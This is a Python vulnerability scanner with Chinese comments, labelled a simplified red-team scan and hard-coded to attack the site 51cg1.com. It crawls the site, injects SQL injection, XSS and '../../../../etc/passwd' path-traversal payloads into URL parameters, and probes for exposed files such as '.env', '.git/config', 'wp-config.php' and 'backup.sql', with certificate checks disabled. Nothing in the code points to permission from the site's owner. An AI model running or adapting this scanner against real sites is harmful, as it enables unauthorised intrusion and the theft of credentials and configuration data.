"""
简化版红队扫描 - 51cg1.com
"""

import requests
import re
from urllib.parse import urljoin, urlparse, parse_qs
from bs4 import BeautifulSoup
import urllib3

# 禁用SSL警告
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SimpleRedTeamScanner:
    def __init__(self, target):
        self.target = target
        self.session = requests.Session()
        self.session.verify = False
        self.visited = set()
        self.vulnerabilities = []
        
    def scan(self):
        print(f"🎯 红队扫描: {self.target}")
        print("=" * 80)
        
        # 1. 信息收集
        self.info_gathering()
        
        # 2. 爬取
        self.crawl()
        
        # 3. 漏洞扫描
        self.vuln_scan()
        
        # 4. 报告
        self.report()
    
    def info_gathering(self):
        print("\n[1] 信息收集")
        print("-" * 80)
        
        try:
            r = self.session.get(self.target, timeout=10)
            print(f"✓ 状态: {r.status_code}")
            print(f"✓ Server: {r.headers.get('Server', 'Unknown')}")
            print(f"✓ X-Powered-By: {r.headers.get('X-Powered-By', 'Unknown')}")
            
            # 检测CMS
            if 'wp-content' in r.text:
                print("✓ CMS: WordPress")
            elif 'typecho' in r.text.lower():
                print("✓ CMS: Typecho")
            elif 'emlog' in r.text.lower():
                print("✓ CMS: Emlog")
                
        except Exception as e:
            print(f"✗ 失败: {e}")
    
    def crawl(self):
        print("\n[2] 爬取网站")
        print("-" * 80)
        
        to_visit = [self.target]
        max_pages = 30
        
        while to_visit and len(self.visited) < max_pages:
            url = to_visit.pop(0)
            
            if url in self.visited:
                continue
                
            try:
                r = self.session.get(url, timeout=5)
                if r.status_code == 200:
                    self.visited.add(url)
                    print(f"✓ {url}")
                    
                    # 提取链接
                    soup = BeautifulSoup(r.text, 'html.parser')
                    for link in soup.find_all('a', href=True):
                        href = link['href']
                        full_url = urljoin(url, href)
                        
                        if urlparse(full_url).netloc == urlparse(self.target).netloc:
                            if full_url not in self.visited and full_url not in to_visit:
                                to_visit.append(full_url)
            except:
                pass
        
        print(f"\n✓ 共爬取 {len(self.visited)} 个页面")
    
    def vuln_scan(self):
        print("\n[3] 漏洞扫描")
        print("-" * 80)
        
        for url in list(self.visited)[:10]:  # 只测试前10个
            # SQL注入
            self.test_sqli(url)
            
            # XSS
            self.test_xss(url)
            
            # 路径遍历
            self.test_lfi(url)
        
        # 敏感文件
        self.test_sensitive_files()
    
    def test_sqli(self, url):
        parsed = urlparse(url)
        if not parsed.query:
            return
            
        params = parse_qs(parsed.query)
        
        payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "1' AND 1=1--",
        ]
        
        for param in params.keys():
            for payload in payloads:
                test_url = url.replace(f"{param}={params[param][0]}", 
                                      f"{param}={payload}")
                
                try:
                    r = self.session.get(test_url, timeout=3)
                    
                    # 检测SQL错误
                    errors = ['SQL syntax', 'mysql_', 'Warning.*mysql', 'PostgreSQL', 'SQLite']
                    for error in errors:
                        if re.search(error, r.text, re.I):
                            self.vulnerabilities.append({
                                'type': 'SQL注入',
                                'severity': 'HIGH',
                                'url': url,
                                'param': param,
                                'payload': payload
                            })
                            print(f"🔥 SQL注入: {url} (参数: {param})")
                            return
                except:
                    pass
    
    def test_xss(self, url):
        parsed = urlparse(url)
        if not parsed.query:
            return
            
        params = parse_qs(parsed.query)
        
        payload = "<script>alert(1)</script>"
        
        for param in params.keys():
            test_url = url.replace(f"{param}={params[param][0]}", 
                                  f"{param}={payload}")
            
            try:
                r = self.session.get(test_url, timeout=3)
                
                if payload in r.text:
                    self.vulnerabilities.append({
                        'type': 'XSS',
                        'severity': 'MEDIUM',
                        'url': url,
                        'param': param
                    })
                    print(f"🔥 XSS: {url} (参数: {param})")
                    return
            except:
                pass
    
    def test_lfi(self, url):
        parsed = urlparse(url)
        if not parsed.query:
            return
            
        params = parse_qs(parsed.query)
        
        payload = "../../../../etc/passwd"
        
        for param in params.keys():
            if any(kw in param.lower() for kw in ['file', 'path', 'page', 'include']):
                test_url = url.replace(f"{param}={params[param][0]}", 
                                      f"{param}={payload}")
                
                try:
                    r = self.session.get(test_url, timeout=3)
                    
                    if 'root:' in r.text:
                        self.vulnerabilities.append({
                            'type': '路径遍历',
                            'severity': 'HIGH',
                            'url': url,
                            'param': param
                        })
                        print(f"🔥 路径遍历: {url} (参数: {param})")
                        return
                except:
                    pass
    
    def test_sensitive_files(self):
        paths = [
            '/.git/config',
            '/.env',
            '/phpinfo.php',
            '/info.php',
            '/admin/',
            '/phpmyadmin/',
            '/config.php',
            '/wp-config.php',
            '/backup.sql',
        ]
        
        for path in paths:
            test_url = urljoin(self.target, path)
            
            try:
                r = self.session.get(test_url, timeout=3)
                if r.status_code == 200 and len(r.text) > 100:
                    self.vulnerabilities.append({
                        'type': '敏感文件',
                        'severity': 'HIGH',
                        'url': test_url
                    })
                    print(f"🔥 敏感文件: {test_url}")
            except:
                pass
    
    def report(self):
        print("\n" + "=" * 80)
        print("📊 扫描报告")
        print("=" * 80)
        
        print(f"\n目标: {self.target}")
        print(f"爬取: {len(self.visited)} 页")
        print(f"漏洞: {len(self.vulnerabilities)} 个")
        
        if self.vulnerabilities:
            print("\n🔥 发现的漏洞:")
            print("-" * 80)
            
            high = [v for v in self.vulnerabilities if v.get('severity') == 'HIGH']
            medium = [v for v in self.vulnerabilities if v.get('severity') == 'MEDIUM']
            
            if high:
                print(f"\n[HIGH] 高危 ({len(high)}个):")
                for v in high:
                    print(f"  • {v['type']}: {v['url']}")
                    if 'param' in v:
                        print(f"    参数: {v['param']}")
                    if 'payload' in v:
                        print(f"    Payload: {v['payload']}")
            
            if medium:
                print(f"\n[MEDIUM] 中危 ({len(medium)}个):")
                for v in medium:
                    print(f"  • {v['type']}: {v['url']}")
                    if 'param' in v:
                        print(f"    参数: {v['param']}")
        else:
            print("\n✓ 未发现明显漏洞")
            print("\n💡 建议:")
            print("  1. 网站可能使用了WAF或输入过滤")
            print("  2. 需要更深入的手工测试")
            print("  3. 尝试测试登录、注册等功能点")
        
        print("\n" + "=" * 80)


if __name__ == "__main__":
    scanner = SimpleRedTeamScanner("http://51cg1.com")
    scanner.scan()
